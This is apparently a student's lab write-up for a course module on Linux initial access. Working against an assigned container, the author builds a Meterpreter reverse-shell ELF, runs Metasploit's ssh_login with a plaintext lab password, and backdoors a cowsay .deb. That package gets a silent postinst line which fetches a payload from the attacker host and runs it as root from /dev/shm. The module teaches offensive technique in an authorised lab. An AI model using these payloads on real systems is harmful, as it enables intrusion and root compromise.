# SEC-335 Initial Access on Linux
 
In this lab I ported the initial-access techniques from the Windows modules to Linux, working against my own assigned container **ws-21** from my Kali VM. I opened three footholds — a backdoored ELF application caught over Meterpreter, a tampered `.deb` package whose install-time script calls back as **root**, and credential reuse over SSH with Metasploit's `ssh_login` — then verified all three and reverted every change.
 
**Target container:** `ws-21` (`192.168.77.50`)
**C2 / attacker (Kali):** `192.168.77.60`
**Access method:** EasyTier mesh VPN (the jump-box access was retired this week — per the announcement we connect from our Kali VMs, and EasyTier puts Kali, the lab server, and the container on one private `192.168.77.0/24` network)
**Payload callback port:** `4444` · **Staging HTTP port:** `8000`
 
## Lesson 1: The lab, ground rules, and EasyTier
 
Access changed this module: instead of SSHing through a jump host, I brought my Kali VM onto the lab's private network with EasyTier, which then let me reach `ws-21` at its `192.168.77.x` address over the tunnel.
 
Installed EasyTier on Kali:
```bash
curl -sSL "https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true" -o /tmp/et-install.sh
sudo bash /tmp/et-install.sh install
```
 
The installer ships a `easytier@default` instance on the default network/port, so I replaced it with my course service file (which pins Kali to `192.168.77.60` on network `ws-21` with the shared secret and the public relay):
```bash
sudo cp ~/Downloads/logan-savage-easytier.service /etc/systemd/system/easytier.service
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
```
 
**Snag worth recording:** my service kept crash-looping with `failed to listen on tcp://0.0.0.0:11010 — Address in use (os error 98)`. The installer's `easytier@default` was already bound to `11010`. Stopping it freed the port:
```bash
sudo systemctl stop easytier@default
sudo systemctl disable easytier@default
sudo systemctl reset-failed easytier.service
sudo systemctl restart easytier.service
sudo easytier-cli peer
```
 
Peers came up: my Kali at `192.168.77.60`, the lab server, and the `ws-21` network nodes.
 
<img width="1068" height="213" alt="01_lesson1_easytier_peers" src="https://github.com/user-attachments/assets/6ba86805-f23a-4cd2-bdfa-3d3fc56b5349" />
 
## Lesson 2: Backdoor an application (ELF)
 
The only change from the Windows lab is the format flag — `-f elf` instead of `-f exe`, because ELF is Linux's native executable format.
 
**On Kali** — generate the payload and stage it:
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=4444 -f elf -o backdoor
python3 -m http.server 8000
```
Handler, in a second Kali terminal:
```bash
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/meterpreter/reverse_tcp; set LHOST 192.168.77.60; set LPORT 4444; run"
```
**On ws-21** — pull and run it:
```bash
curl http://192.168.77.60:8000/backdoor -o /tmp/backdoor
chmod +x /tmp/backdoor
/tmp/backdoor &
```
Caught **Meterpreter session 1** (`192.168.77.60:4444 -> 192.168.77.50:50086`), running as `tcarpenter` — the user who executed it.
 
`hostname` and `whoami` return "Unknown command" at the `meterpreter >` prompt (they aren't Linux-Meterpreter commands), so I dropped to a `shell` to run them, which returned `ws-21` / `tcarpenter`.
 
<img width="831" height="400" alt="02_lesson2_meterpreter_hostname" src="https://github.com/user-attachments/assets/bcb2dd0c-6b5c-4219-9f5f-1238386531ac" />
 
### Enumeration: which commands cross over
 
I ran six Meterpreter enumeration commands against the Linux session:
 
| Meterpreter command | Worked on Linux? | Notes |
|---|:--:|---|
| `sysinfo` | **Y** | `ws-21`, Ubuntu 22.04, x64, Meterpreter `x64/linux` — identical behavior |
| `getuid` | **Y** | `Server username: tcarpenter` |
| `getpid` | **Y** | PID of the `/tmp/backdoor` process |
| `ps` | **Y** | Full process list, but the `Path` column is empty — thinner output than Windows |
| `ipconfig` | **Y** | Lists `lo`, `tun0 = 192.168.77.50` (the EasyTier tunnel I attacked over), `eth0 = 192.168.200.31` |
| `hashdump` | **N** | Requires the `priv` extension; `load priv` fails — *"not supported by this Meterpreter type (x64/linux)"*. Windows-only. |
 
The takeaway: the payload-level info commands cross over, but `hashdump` depends on the Windows `priv` extension, so it's absent on Linux.
 
<img width="344" height="111" alt="03_lesson2_enum_1_sysinfo_getuid_getpid" src="https://github.com/user-attachments/assets/14144880-e66f-4d65-bbf8-05cce4ef563b" />

<img width="423" height="472" alt="03_lesson2_enum_2_ps" src="https://github.com/user-attachments/assets/ac39216d-d075-4a49-b210-bc15061abc54" />

<img width="620" height="115" alt="03_lesson2_enum_3_hashdump" src="https://github.com/user-attachments/assets/b4ed60bf-4692-4d32-b136-0588647f16fe" />

<img width="286" height="410" alt="03_lesson2_enum_4_ipconfig" src="https://github.com/user-attachments/assets/aa7201aa-37e1-47ea-a5f4-abe66447451d" />
 
## Lesson 3: Backdoor a .deb package
 
Debian maintainer scripts run at install time, and `postinst` runs **as root** under `dpkg -i` — so a payload hidden there executes with root privileges. I used a small real package (`cowsay`) so the rebuild is instant.
 
**On Kali** — base64-encode the ELF so it crosses as text (served by the same `:8000` staging):
```bash
base64 backdoor > y.b
```
**On ws-21** — unpack, add the silent callback to `postinst`, rebuild, install:
```bash
dpkg-deb -R cowsay_3.03+dfsg2-8_all.deb cowsay_mod
printf '#!/bin/sh\n' > cowsay_mod/DEBIAN/postinst
echo 'curl --silent http://192.168.77.60:8000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 &' >> cowsay_mod/DEBIAN/postinst
chmod 0755 cowsay_mod/DEBIAN/postinst
mv cowsay_3.03+dfsg2-8_all.deb cowsay_3.03+dfsg2-8_all.deb.bk
dpkg-deb -b cowsay_mod cowsay_3.03+dfsg2-8_all.deb
sudo dpkg -i cowsay_3.03+dfsg2-8_all.deb
```
 
Each piece of the `postinst` line does one job: `curl --silent … | base64 -d > /dev/shm/runrun` pulls and decodes the payload into RAM-backed `/dev/shm` (fileless — never touches disk); `chmod +x` makes it runnable; `>/dev/null 2>&1` silences it; and the trailing `&` backgrounds it so the installer returns immediately and stays clean.
 
The install output was completely normal (`Unpacking → Setting up cowsay → Processing triggers`) with no trace of the payload, and the handler caught a new session — this time **`root @ ws-21`**, because `postinst` ran as root. Same payload as Lesson 2, far higher privileges — that's why attackers hide in packages.
 
[Task 3 Video](https://drive.google.com/file/d/1_lrTNOBBa98Kh1-2RcKWfC_Ip3PZddG4/view?usp=sharing)

<img width="723" height="451" alt="04b_lesson3_sessions_root_callback" src="https://github.com/user-attachments/assets/f1db4623-3c39-4f6f-9d5f-55a9847e290e" />
 
## Lesson 4: Stolen credentials (ssh_login)
 
Reused credentials are a quiet way in. I pointed Metasploit's `ssh_login` at my own container with the course account I already hold.
 
```
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS 192.168.77.50
set RPORT 22
set USERNAME tcarpenter
set PASSWORD ChamplainPickles1
run
sessions
```
 
`run` reported `Success: 'tcarpenter:ChamplainPickles1'` and opened **session 4** (`Type: shell`), with `id` confirming `uid=1001(tcarpenter) … groups=…,27(sudo)` on `ws-21`. Running `show options` first is the habit the lesson is after — most failed runs are an unset value. (My first attempt had `RHOSTS` set to the wrong host and returned no session, which was a good reminder to check `show options`.)
 
<img width="722" height="542" alt="05_lesson4_ssh_login_sessions" src="https://github.com/user-attachments/assets/66ce811d-6737-453e-adf3-f63663e9463e" />
 
## Lesson 5: Verify, document, clean up
 
Verification checklist — all true on ws-21:
 
| Check | Result |
|---|---|
| ELF payload session | ✅ session 1, `tcarpenter @ ws-21` |
| Enumeration table | ✅ six rows filled (5 Y / 1 N) |
| Backdoored `.deb` | ✅ install silent, session arrived as **root** |
| `ssh_login` session | ✅ session 4, shell as `tcarpenter` (sudo) |
| Payload removed | ✅ `/dev/shm/runrun` deleted |
| No strays | ✅ `ps aux` shows no payload processes |
 
Teardown:
```bash
# ws-21
sudo rm -f /dev/shm/runrun
ps aux | grep -iE 'runrun|backdoor' | grep -v grep || echo "No payload processes running"
sudo dpkg -r cowsay
rm -f /tmp/backdoor
# Kali (msfconsole)
sessions -K
jobs -K
```
 
<img width="708" height="162" alt="06_lesson5_cleanup_dev_shm" src="https://github.com/user-attachments/assets/cde8c9e4-3619-497b-a534-64997a6384dc" />

<img width="720" height="132" alt="06_lesson5_cleanup_no_strays" src="https://github.com/user-attachments/assets/4bbfb9a1-95b4-4c29-ad83-14cfdd467b1f" />

<img width="478" height="169" alt="06b_kali_teardown_sessions_jobs_killed" src="https://github.com/user-attachments/assets/7ef61b1a-5be4-410b-b36d-9be0f259777d" />
 
## Reflection
 
Two things stood out. First, most of the time went to the EasyTier access change, not the attacks — the service kept crash-looping until I spotted `Address in use (os error 98)` in `journalctl` and realized the installer's `easytier@default` was already holding port `11010`; reading the log down to the actual error line was what fixed it. Second, the clearest lesson of the three footholds is the privilege difference: the ELF ran as whatever user launched it (`tcarpenter`), but the `.deb`'s `postinst` runs as root during `dpkg -i`, so the package backdoor handed me a root session for the same payload — which is exactly why package tampering is such effective cover.